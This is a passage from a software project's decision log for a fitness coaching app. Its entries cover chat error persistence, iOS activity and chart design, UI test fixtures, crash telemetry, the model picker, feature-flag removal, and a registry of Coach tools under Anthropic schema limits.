**References:** issue #316, `apps/web/src/app/api/chat/route.ts`

---

## 2026-05-11: Defer #274b (Whoop-disconnect push); retain #274c (iOS reconnect button)

**Decision:** Mark issue #274b (`needs_reauth` 0→1 detection + "Whoop disconnected" push notification) as deferred — fold into the Pillar E rules engine pattern when issue 4-D (stress-after-meeting) lands. Keep issue #274c (iOS Settings tab reconnect button) on the immediate slate as a small UX gap fix.

**Rationale:** #274b is one instance of the "system notices X → send push" pattern; building it now in isolation means throwaway one-off code when the rules engine forces a uniform pattern later. #274c is independent — without a reconnect button, iOS users have no path to re-auth Whoop from the app, which is a real gap unrelated to push infrastructure. Note: this decision predates the project-direction shift to scalable BYOK. With the shift, both items move to the post-Phase-D iOS surface polish queue; revisit when iOS surface work resumes.

**Status:** deferred

**References:** issue #274b, issue #274c, PR #283 (APNs foundation), `memory/project_direction.md`

---

## 2026-12-07: Persist failed Coach turns as an `error` assistant row

**Decision:** When a Coach turn fails (error or timeout, not a user abort), `runAndPersistCoachTurn` stores the user's prompt plus an assistant row with `chat_messages.status = 'error'` and a short plain-language explanation, before the SSE `error` event is sent. A new thread also gets its deterministic title on failure (stream and non-stream). `getChatThreadConversation` drops error rows and the user prompt they answered, so a retry never reaches the model with a duplicated or consecutive user turn; `last_preview` skips error rows. `/api/threads/[id]` exposes `status: "error"`. User aborts keep the `status='aborted'` partial-persist path unchanged.

**Rationale:** A failed turn used to persist nothing. A client that lost the SSE connection (iOS backgrounded) never saw the `error` event, and its recovery (assistant row after the baseline) waited forever on "Replying…" while the question was lost. A stored terminal row fixes every client at once. The `status` column already existed, so no schema change. The web Retry still resends, and treats a stored error row as "absent" so it does not duplicate the prompt.

**Status:** active

**References:** `apps/web/src/lib/coach/persistence.ts`, `apps/web/src/lib/db/coach.ts`, `apps/web/src/app/api/chat/route.ts`, issue #316 (aborted path)

---

## 2026-12-08: `/api/ios/activity` buckets by the session's local start, not its stored date

**Decision:** `GET /api/ios/activity` returns the Activity tab's training log as calendar weeks (Monday to Sunday). A session's week comes from its start instant in the user's timezone (saved `tz`, then the account's, then UTC), falling back to the stored `workouts.date` only when the row has no timestamp. Sessions under 3 minutes (`MIN_SESSION_SEC`) are dropped from the log, totals, records and year counts. `longest_run` is all-time; `biggest_run_week` and `year` are the current calendar year.

**Rationale:** A run late on Sunday evening is already Monday in UTC, and stored dates have been filed under the wrong day before (#345). Deciding from the instant keeps a week's totals right whichever way a row was dated. The 3-minute floor removes auto-detected false starts that otherwise split a day's run into "Two runs" and inflate the session count.

**Status:** active

**References:** `apps/web/src/app/api/ios/activity/route.ts`, `apps/web/src/app/api/ios/activity/contract.ts`, `apps/web/src/lib/ios/activity.ts`

---

## 2026-12-08: A landform plots a trend, and the rows scroll above a fixed ground

**Decision:** `LandformShape` never plots raw readings. It applies a reflected Gaussian (sigma 1.9 days for 30 days, 2 for 90, 1.3 weeks for a weekly series), keeps knots at least 9 pt apart, pulls the newest knots onto the latest reading, and draws a Catmull-Rom curve on a scale of 12% below the lowest knot to 6% above the highest. On Today the capsule and its one link are pinned outside the scroll view, the rows scroll above them, and the ground is fixed to the pane bottom; "Yesterday and earlier days" is the last row of the day rows, not a second link under the capsule. Folded, the ground sinks away as the page scrolls and the rows are clipped above it.

**Rationale:** On a real month the raw readings flip by 20 or more points a day, so a ridge through them is a comb that reads as a chart, and the one distinctive shape on a screen has to read as ground. A fixed ground and a pinned capsule keep the page from growing when a day has workouts; the old layout pushed the capsule off the pane. Monotone cubics (the first build) were swapped for Catmull-Rom because the Gaussian already removes the spikes a monotone curve exists to tame.

**Status:** active

**References:** `docs/design/coach-design-system.md`, `apps/ios/Sources/Shared/LandformShape.swift`, `apps/ios/Sources/Dashboard/TodayScreen.swift`, PR #723

---

## 2026-12-08: Coach, Plans and Settings follow the review: exact short ridges, no day stamps, Settings pushed

**Decision:** Charts with few points (Coach's inline chart, the Plans week, a running plan's weekly miles) draw the ridge through every value (`LandformShape.Sigma.exact`); the Gaussian trend stays for 30 and 90 day series. Coach drops the "Today" day stamp and the "Show as a table" row (a table remains only when a chart has fewer than 3 readings), and an empty or loading thread shows the canvas and composer, not skeleton bars. In portrait a Coach turn is two columns (the question and the read sentence left, the answer right). Settings is a page pushed from Today's navigation stack, with the system's Back, not a sheet with Done. Separators in visible copy are commas, and "5x5" reads "5 × 5".

**Rationale:** A five-point week smoothed by a wide kernel is a different line from the one the numbers describe, and the labels sit on the points. A day stamp and a table toggle repeated what the thread already says. A sheet with Done put Settings on a different level from the pages it sits beside. Middle dots read as clutter at 15 pt.

**Status:** active

**References:** `apps/ios/Sources/Shared/LandformShape.swift`, `apps/ios/Sources/CoachInlineChartView.swift`, `apps/ios/Sources/SettingsView.swift`, PR #725

---

## 2026-12-08: iOS Activity is one training log; the old stats pages are removed, not hidden

**Decision:** The iOS Activity tab is the training log (calendar weeks, a run landform, Lens All/Runs/Walks/Other) with run detail, Metric history (recovery, sleep, strain, steps, HRV, resting heart rate; 30 or 90 days) and Year behind it. The old Workouts page, Trends hub ledger, Weekly, Training load, Progress, Stats and Year review pages, `RangePicker` and the Activity segmented control are deleted, along with the sleep-regularity and recovery-outlook loaders only they used. Run detail colours heart-rate zones by percent of max (floors 60/70/80/90) because the Garmin payload carries zone minutes but no thresholds. The heart-rate figure is Garmin's when there is one, with Whoop's named in the note when the two differ by 3 bpm or more. Year has no vitals rows: `/api/ios/stats` has no best-recovery, HRV or resting-heart-rate records for the year, and a "90 days" row on a year page would be a different question (see the 2026-12-08 entry on Activity review fixes).

**Rationale:** The design system asks for one focal point per screen and the log answers the question the tab is opened for. Keeping the old pages reachable would leave two ways to the same numbers. No server endpoint changed, so the web app and older clients are unaffected.

**Status:** active

**References:** `docs/design/coach-design-system.md`, `apps/ios/Sources/Activity/`, PR for `feat/ios-activity-log`

---

## 2026-12-08: Activity review fixes: per-series smoothing, a ramped current week, a no-route ground

**Decision:** Landform smoothing is per series: sigma 0.8 days for a 30-day metric history, 2 days for 90 days, 1.3 weeks for a weekly series (Today's recovery month stays at 1.9). A week still in progress is held out of the trend and added as the last knot, so the ridge ramps to it over one week's width instead of falling off a cliff or dragging the weeks before it down (`partialLast`). A dot that marks a session's week is drawn on the ridge at that week (`Landform.Mark`). A run with no heart-rate series stands on the sport's last 12 weeks (run distance from the server series, minutes for other sports); a run with a Garmin series stands on its heart-rate curve; a run with a route stands on its map. Year drops the three 90-day vitals rows rather than label them wrongly. The first folded screen of the Log and Year is exactly one pane tall, with the ground as its background and only the rows that fit above it (`FoldedFit`); the rest scroll below. Map attribution sits on the text edge, and the camera is compensated for the safe-area inset that puts it there.

**Rationale:** A designer review of the first Activity build found the weekly ground cliffed at the unfinished week, run detail had no ground without a route, and the folded first screen let rows run onto the ground. The numbers come from the mockups' own ridge shapes. The vitals rows would need a new endpoint for whole-year records; that is a server change outside this PR.

**Status:** active

**References:** `apps/ios/Sources/Shared/LandformShape.swift`, `apps/ios/Sources/Shared/FoldedFit.swift`, `apps/ios/Sources/Activity/RunDetailModel.swift`, `apps/ios/Sources/Activity/RoutePlate.swift`, PR #724

---

## 2026-12-08: iOS UI tests run against in-process fixtures, in their own scheme

**Decision:** `apps/ios/UITests` holds XCUITests that launch the real app with `-COACH_UI_FIXTURES 1` (DEBUG only). `UIFixtures` answers every `APIClient` request in-process with synthetic data, so no server, network or real data is involved. The tests are in the `CoachUI` scheme (`xcodebuild test -scheme CoachUI`), not the `Coach` scheme, so the Xcode Cloud Verify run stays unit tests only. Tabs are switched with the ⌘1 to ⌘4 commands, because the Duo draws a rail, not a tab bar. A DEBUG stall probe reports the worst main-thread gap to the test.

**Rationale:** The crash on fast tab switching and the stuck tab-bar highlight were reported from a device with no crash log available. A loop that switches tabs as fast as XCUITest can, on synthetic data, is the regression test; a UI run takes about 25 minutes, too slow and too simulator-bound for Verify. The simulator cannot fold, so the folded layout is covered by the Duo's outer size and the regular width by an iPad simulator.

**Status:** active

**References:** `apps/ios/Sources/UIFixtures.swift`, `apps/ios/UITests/TabSwitchingUITests.swift`, `apps/ios/project.yml`

---

## 2026-12-08: iOS UI fixtures at account scale, and a 1 s main-thread budget

**Decision:** `-COACH_UI_FIXTURES scale` answers the same routes as `1` with an account's worth of generated data (`UIFixturesScale.swift`): about 950 workouts over three years (some runs carry a synthetic route and heart-rate series), 35 conversations, one of them 60 long Markdown messages, paged `/api/ios/activity` weeks. It is deterministic and has no real dates, titles or places. `ScaleHangUITests` (`CoachUI` scheme) drives tab switches, Activity history scrolling, Year and the long conversation against it and fails if any step holds the main thread for 1 s or more.

**Rationale:** TestFlight build 180 was killed by the scene-update watchdog (10 s in one SwiftUI layout pass on the main thread) on an account with about 943 workouts. The `1` fixtures have a handful of rows, so a cost that grows with history never showed. A budget of 1 s is four times the old 250 ms: the simulator's first Coach visit is about 0.4 s with or without scale, and the aim is to catch a hang, not to police frames. The simulator has no fold and no Duo inner display, so regular width is the iPad simulator and the folded layout is the Duo's outer display.

**Status:** active

**References:** `apps/ios/Sources/UIFixturesScale.swift`, `apps/ios/UITests/ScaleHangUITests.swift`

---

## 2026-12-08: Hang and crash telemetry goes to client_logs, release builds included

**Decision:** The iOS app reports hangs and crashes through `ClientLogger`, so they land in `client_logs` with no schema or server change. Two sources, both on in release builds: MetricKit diagnostics (`metrickit_hang`, `metrickit_crash`, `metrickit_cpu_exception`, delivered on the launch after the event, parsed and sent off the main thread), and an in-app main-thread stall watchdog that pings the main queue every 500 ms and treats 2 s without an answer as a stall. A stall writes a `UserDefaults` marker (start time, screen, pose, build); recovery logs `main_thread_stall` (at most one per 30 s) and clears it, and a marker found at launch means the last run was killed mid-stall and logs `main_thread_stall_killed`. Backgrounding or terminating clears the marker, so a normal exit leaves none. Call stacks are sent as `Binary+0xOffset` frames, leaf first, with each binary's UUID once in a map, trimmed from the root end to fit the 4 KB `details` cap, and split across up to 3 events sharing a `diag_id` when needed. `ScreenTracker` names the current screen and pose behind a lock so the watchdog can read it from its own thread.

**Rationale:** The iPhone Duo was killed four times by the scene-update watchdog (0x8BADF00D) in one SwiftUI layout pass while switching tabs quickly, and no simulator run reproduces it. The next occurrence must say which screen it was on and what the main thread was doing without George doing anything. MetricKit gives the stack of a hang or a kill; the watchdog gives the screen, and still reports when the OS never delivers a diagnostic. 2 s is long enough to ignore ordinary slow frames and well short of the 10 s kill. The watchdog is not started in the unit-test host, where tests block the main thread on purpose.

**Status:** active

**References:** `apps/ios/Sources/Telemetry/`, `apps/web/src/app/api/log/client/route.ts`

---

## 2026-12-08: The device-check list becomes XCUITests; the wide poses run on an iPad simulator

**Decision:** The behaviours that were left to be tried on a Duo (folded Activity lenses, graph scrub on Today and Activity, the landscape run page's back swipe, the Coach composer and Plans day labels against the tab bar, Settings' Back) are `DeviceChecksUITests` in the `CoachUI` scheme. They use richer synthetic data behind `-COACH_UI_DEVICE_CHECKS 1` (`DeviceCheckFixtures`: a month of recovery, eight weeks of sessions, a run with an invented route, a week of recovery for Plans), answered after 250 ms like a network. XCUITest cannot read the screen while its own finger is down, so the scrub readout and the route plate note what they showed to a DEBUG-only `UIProbe` and the test reads the notes after the gesture. With fixtures on, `Landform` also exposes the ground, the readout and the day labels to the accessibility tree; the shipped tree is unchanged. A simulator shows one display: the Duo simulator is the cover display only (the folded pose, with a trailing rail), so the wide landscape and portrait poses run on an iPad simulator (regular width, no real hinge, a top tab bar), and a compact iPhone's bottom tab bar is skipped for the checks about the rail.

**Rationale:** A check that needs the Duo's inner display (its real hinge, the rail beside it) cannot be automated on a simulator; those stay on the list for a person. What can be automated shrinks the list to what only a person can judge (haptics, blur). Instant answers are unlike a network, so the device-check fixtures answer after 250 ms. Running these tests found a real bug: Plans stayed blank when a load finished before the screen had first appeared (a scene or sync reload at launch); `PlansView` now ignores those reloads until it has appeared.

**Status:** active

**References:** `apps/ios/UITests/DeviceChecksUITests.swift`, `apps/ios/Sources/DeviceCheckFixtures.swift`, `apps/ios/Sources/Shared/Landform.swift`

---

## 2026-12-09: Settings gets grouped surfaces; provider health comes from the last Coach turn

**Decision:** iOS Settings is the one page that breaks the design system's "no section on its own surface" rule: its sections are inset groups on `ground`, values end in one column, and the folded page title sits where Activity's does. The Model row and the chat's model line open the same model sheet (`CoachModelSheet` over the app's one `CoachModelStore`), which shows the current model and reasoning, each provider's state with a link to its key form, and reasoning choices inline under the chosen model. A provider's state combines its model catalog with a new read-only `recent_failure` on `/api/me/cursor-models` and `/api/me/anthropic-models`: the user's latest Coach turn on that provider (the one that started last), when it failed with `quota` or `invalid_key`, read from `chat_logs.details`. A failure from before the provider's key was last saved or removed doesn't count; two nullable columns, `user_settings.anthropic_key_set_at` and `cursor_key_set_at`, record when that was. A conversation that takes more than 450 ms to load says so instead of showing an empty canvas.

**Rationale:** George could not find his way around the undivided Settings column, and a rejected Anthropic key and an exhausted Cursor plan were invisible until a send failed. A catalog alone cannot say a plan is out of usage (Cursor still lists its models), so the signal has to come from the last real turn; a later successful turn on the same provider clears it. The 2026-12-08 rule that a loading thread shows only the canvas assumed loads finish quickly; a slow or cancelled load looked the same as a broken thread.

**Status:** active, except the model sheet layout ("Now using", provider surfaces, reasoning inline under the chosen model), superseded by 2026-12-09 "The model sheet is a provider lens over one list, with reasoning pinned at the bottom"

**References:** `apps/ios/Sources/SettingsView.swift`, `apps/ios/Sources/CoachModelPicker.swift`, `apps/ios/Sources/CoachModelStore.swift`, `apps/web/src/lib/db/logs.ts`, `docs/design/coach-design-system.md`

---

## 2026-12-09: One Coach model store for the app; saves queue; preference and provider health are kept apart

**Decision:** The iOS app has one `CoachModelStore` (`CoachModelStore.shared`) that the chat's model line, its sheet and Settings all read; the per-presenter stores and the `CoachModelSelectionCache` that synced them are gone. Saves run one at a time in the order they were made, each sending only its own change (model, effort or Cursor values); the shown preference is the last server-confirmed one with the changes still waiting applied on top, so a failed save falls back to what the server holds. The preference and the provider catalogs (models, `recent_failure`, status, and when they were fetched) are separate: a save never changes health or its freshness. Fetches are numbered so an older answer never overwrites a newer one, and a fetch's preference is dropped if a save started or settled while it ran. When a reply ends, only a fetch that starts after that counts, so a refresh already in flight is followed by one quiet fetch. A message waits for any model change still saving ("Saving model…"), so the reply runs on the model shown; if the change fails, the message isn't sent and the draft is kept. The wait can be stopped (Stop, or leaving the chat), which ends only the wait, not the save, and gives up after 30 seconds like a failed save. Each chat request names the model confirmed when the wait ended (`expected_model`); the server compares it with the saved settings before running or saving anything and answers 409 `model_changed` on a mismatch. The app then resends once, if what it shows is confirmed; a second refusal hands the draft back. A request without the field runs as before. Sign-out cancels the old account's fetch and clears its loading count.

**Rationale:** Review of #749 reproduced, with the real store, overlapping saves that left the stores disagreeing with the server, a save from an older Settings store erasing the chat's newer "Out of usage", and a turn-end refresh that joined an earlier request and missed the turn's failure. All three came from several stores kept in step by broadcast; one store has nothing to keep in step. Opening the picker still never blocks (#745): a refresh of a list already shown is quiet, and catalogs fetched in the last 30 to 60 seconds are reused.

**Status:** active

**References:** `apps/ios/Sources/CoachModelStore.swift`, `apps/ios/Sources/CoachModelSelection.swift`, `apps/ios/Tests/CoachModelStoreTests.swift`, `apps/web/src/lib/coach/expected-model.ts`, `apps/web/src/app/api/chat/route.ts`

---

## 2026-12-09: Coach, Plans, Settings and the utility pages on the Coach design system (web)

**Decision:** Web `/coach`, `/plans`, `/settings` and the utility pages (`/alerts /baselines /compare /data-health /day /environment /report /share/today /logs /perf /recovery/drivers /sleep/regularity /welcome /signin`) use the Coach tokens and the PR 1 primitives (`MarginRow`, `Landform`, `Lens`, `InkCapsule`, `WeekHeading`): no cards, bordered boxes, chips or pills, uppercase tracked labels, gradients or accent colors; a state is said in words, and color is only the recovery landform fill (and run blue for workouts). The Coach work disclosure, tool calls and charts are rewritten on the same terms (`CoachChartCard` replaces the Recharts inline and rich charts and draws a `Landform`). Plans reads like the iOS screen (a guidance sentence from `lib/plans/guidance.ts`, saved plans as rows, a plan's days and exercises side by side). Utility pages share a small kit, `components/page-kit` (`Page`, `Section`, `Intro` + `Lens`, `Note`, `Empty`, `TrendLandform`), so they do not restyle the global `.card` classes that the Activity, Workouts and Stats pages still use. Their `--figure-column` is 128 px (a figure there can be "363 min/wk"). Dead Aurora and Quiet Instrument rules were removed from `globals.css`, `quiet-instrument.css` and `theme.css` (grep-verified; `.kpi` and `.card` rules, and anything the Activity/Workouts/Stats pages use, stay).

**Rationale:** The iOS app had already moved; the web was the last place the old look lived. Restyling pages one by one with local overrides would have left two systems in the stylesheet, so the pages move together and the shared kit keeps their markup uniform. Dropping the old classes only where nothing references them lets the pages still on `.card` ship in PR 2 without a visual break. Two things to know: a container cannot be styled by its own `@container` query (Today and Plans use `.root > *` for the container-dependent variables), and Settings, Logs and Perf keep their data and testids, with only markup and style assertions updated in their tests. Production has no workout plans yet, so the Plans screens were checked against two synthetic plans in a local database copy only.

**Status:** active

**References:** `apps/web/src/components/page-kit/`, `apps/web/src/components/plans/`, `apps/web/src/styles/coach.css`, `apps/web/src/app/(dashboard)/settings/settings.module.css`

---

## 2026-12-09: The model sheet is a provider lens over one list, with reasoning pinned at the bottom

**Decision:** The iOS model sheet (`CoachModelSheet`, opened from the chat's model button and from Settings) is a `Lens` of provider words (Anthropic, Cursor, ChatGPT when it's set up) over one flat list of that provider's models. The rows are 44 pt with no dividers or surfaces: the maker's mark in one aligned column (blank for a model with no known mark), then the name, which is semibold with a check when chosen. Older versions still fold behind "N older". The lens opens on the chosen model's provider. A working provider says nothing. A broken one carries its symbol on its lens word, and its list opens with the reason and the one-tap fix. "Check providers again" is offered only there. Reasoning is a stepped track (`ReasoningTrack`) pinned to the bottom of the sheet, always for the chosen model. It is named "For <model>" while another provider's list is shown. It saves once, when the finger lifts. A Cursor on/off parameter is a switch in the same place, and a model with no setting gets one quiet line. Searching swaps the lens for one list of every match across providers, older versions included, each naming its provider. "Now using", the status row, the inset-group surfaces and the reasoning chips are gone. The sheet's content inset is the inline title's (16 pt in the sheet, the 24 pt text edge on the folded Duo).

**Rationale:** George found the old sheet "vibe coded": a "Now using" block repeated the selection, providers were headed sections on surfaces with a hairline under every 56 pt row, and the reasoning chips opened under the chosen model and pushed the list down. Choosing among the current Claude models took a full screen, and Cursor and ChatGPT took two more. Of three mockups (lens and track; one list with providers in a margin column; a system menu with no sheet), he chose the lens and track with the margin list's maker marks. Choosing a model and its reasoning now fits on the folded screen with nothing to scroll. The track is custom because the deployment target is iOS 17, before stepped `Slider` ticks.

**Status:** active

**References:** `apps/ios/Sources/CoachModelPicker.swift`, `apps/ios/Sources/ReasoningTrack.swift`, `apps/ios/Sources/Shared/Lens.swift`, `apps/ios/UITests/DeviceChecksUITests.swift` (`testModelSheet`), `docs/design/coach-design-system.md`

---

## 2026-12-10: The web command palette and its COMMAND_PALETTE flag are removed

**Decision:** The Cmd/Ctrl-K quick-jump palette (`CommandPalette`, `lib/ui/palette.ts`, `lib/ui/command-palette-flag.ts`) and the `COMMAND_PALETTE` flag are deleted, including the registry entry shown in Settings → Features and the rail trigger slot. `RANGE_PAGES` moved into `nav-model.ts`, its only remaining user. Earlier entries that mention the palette are left as written.

**Rationale:** Owner decision: it should not exist. The flag was off in production, so no one loses anything. A leftover `feature_flag:COMMAND_PALETTE` row in `app_settings` is harmless and was not touched.

**Status:** active

**References:** `apps/web/src/components/chrome/Rail.tsx`, `apps/web/src/components/chrome/nav-model.ts`, `apps/web/src/lib/feature-flags.ts`

---

## 2026-12-10: Runtime feature flags are removed, and the features behind them deleted

**Decision:** The feature-flag system is gone: the registry (`lib/feature-flags.ts`), the `app_settings` override reader and writer, the override hook for pure modules, `GET`/`POST /api/feature-flags`, the Settings → Features card, the `instrumentation.ts` that registered the reader, and every `*-flag.ts` gate. Every feature that sat behind a flag is deleted, except two that become permanent (no gate, always on) because switching them off would misread real users' data: `MULTI_DEVICE` (one main device supplies daily metrics; `/api/me/devices`, source-aware daily reads, the "What do you wear?" onboarding step and the Devices card) and `GARMIN` (the connector card, the sync after each Whoop sync and on the keepalive tick, Garmin sport/distance/run metrics on workouts, the VO2 max trend). Deleted: Training load (`/api/ios/load`), Health alerts (`/alerts`, its nav badge, `/api/ios/health-alerts`), Day detail (`/day`, `/day/[date]`, `/api/ios/day`), Sleep regularity (`/sleep/regularity`, `/api/ios/sleep/regularity`), Weekly review (`/api/ios/weekly`), Year in review API (`/api/ios/year`), Health report (`/report`, `/api/ios/health-report`), Data health (`/data-health`, `/api/ios/data-health`), Baselines (`/baselines`), Period compare (`/compare`), Environment (`/environment` and its Open-Meteo weather/daylight/air-quality refresh), Recovery drivers page (`/recovery/drivers`) and the drivers analytics, Share card (`/share/today`, `/api/share/today`), Recovery outlook (`/api/ios/recovery/outlook`), Sleep plan, the Overview morning-brief card, and Data export (`GET /api/export`, the Settings "Export my data" card, `docs/data-export.md`). Code that only those features used went with them. The Frame morning-brief publisher is a different feature and stays. Operational switches that were never in the registry (`ENABLE_PUSH_DEBUG`, `COACH_*`, `WHOOP_REAUTH_PUSH`, …) stay: they are deploy config.

**Rationale:** Owner decision. The flags hid features nobody could see or use, and several of the endpoints had no caller after the iOS redesign. Keeping them meant carrying their code, tests and docs for pages that were off in production. Nothing was dropped from the database: the `environment_daily` table definition stays (the schema is additive-only), and leftover `feature_flag:*` rows in `app_settings` and any feature tables are unused and untouched. Old iOS builds that still call a deleted route get a 404 from the API catch-all, which the app already treats as "feature off" (and `/api/feature-flags` 404 as "not admin"). The owner may bring a deleted feature back later; each one is intact at the parent of this change (`git show <sha>:<path>`), and the PR description lists the revival SHA.

**Status:** active

**References:** `apps/web/src/lib/db/daily-source.ts`, `apps/web/src/lib/today-page.ts`, `apps/web/src/app/(dashboard)/settings/layout.tsx`, `apps/web/src/lib/analytics/calendarDate.ts`

---

## 2026-12-10: Coach tools live in one provider-neutral registry

**Decision:** Every Coach tool is one entry in `lib/coach/tool-registry.ts`: `name`, `description`, `input_schema`, `kit` (`health_data`, `plans`, `garmin_workouts`, `sync`), `access` (`read` or `write`), an optional `requires` (a connection the user must have), `anthropicStrict`, and an optional `cache_control`. The registry decides WHAT tools exist. `selectCoachTools(userId)` (`tool-selection.ts`) decides which of them one user gets this turn: the three Garmin workout tools need Garmin Connect linked (`connected` or `needs_reconnect`, so the Coach can say "reconnect"), and every other tool is unconditional. `executeTool` checks the same selection, so a call to a tool the user was not given is rejected, not run. Each provider has an adapter that decides HOW the selection is presented and enforces that provider's limits: the Anthropic loop (`anthropic-tool-budget.ts`, `loop.ts`), the ChatGPT Responses provider (`chatgpt-provider.ts`, always `strict: false`, serial writes taken from `access === "write"`), and the Cursor MCP server (`coach-mcp/`, plus the MCP-only `view_chat_image`). `CoachToolName`, the turn router's tool lists and the MCP allowlist are derived from the registry. The system prompt keeps describing the Garmin tools in its shared cached block; a user without them gets a short per-user note instead. Adding or removing a tool is one registry entry plus its handler in `tools.ts`; `tool-registry.test.ts` fails if either side is missing.

Anthropic strict tool schemas share a per-request budget (documented limits, combined across all strict tools): 20 strict tools, 24 optional parameters (every property not in its object's `required`, at every nesting level), 16 union-type parameters (`anyOf` or a type array), plus an internal "Schema is too complex for compilation" limit that cannot be predicted. Three guards: a CI test fails when the strict set of the full registry exceeds 20/24/16 (today 12 tools, 6 optional, 3 union); at runtime `buildAnthropicTools` demotes strict tools to non-strict, last in registry order first, until the set fits, and logs a warning, so an over-limit request is never sent; and if Anthropic still answers a 400 that names strict-schema complexity, the loop retries that request once with every tool non-strict, then stays non-strict for the turn. No other 400 is retried. `schedule_garmin_workouts` and `remove_scheduled_workout` are `anthropicStrict: false`: strict mode requires every property, so their optional fields would become required-nullable and spend the union budget, and their handlers already validate input strictly at runtime.

**Rationale:** Production incident: PR #786 added the Garmin workout tools to the single `TOOLS` array and every Claude Coach call began failing with a 400, "Schemas contains too many optional parameters (36) ... (limit: 24)". Six optional parameters before the change; `schedule_garmin_workouts` alone has 27. Tools were also listed by hand in four places (`TOOLS`, the ChatGPT write list, the MCP allowlist, the router's lists), so each new tool meant several edits and one bad tool could break every provider. One registry removes the duplicate lists; per-provider adapters contain provider limits; per-user selection keeps tools the user cannot use out of the prompt and out of the schema budget.

**Future:** Enforce the turn router's kit subsets (it stays shadow-only; its `allowedTools` can become kit selections from this registry). Once the tool count grows to a few dozen, adopt Anthropic's tool search with `defer_loading` so only the tools a turn needs enter the context and the strict budget.

**Status:** active

**References:** `apps/web/src/lib/coach/tool-registry.ts`, `apps/web/src/lib/coach/tool-selection.ts`, `apps/web/src/lib/coach/anthropic-tool-budget.ts`, `apps/web/src/lib/coach/anthropic-tool-budget.test.ts`, `apps/web/src/lib/coach/loop.ts`, `apps/web/src/lib/coach/chatgpt-provider.ts`, `apps/web/src/coach-mcp/server.ts`
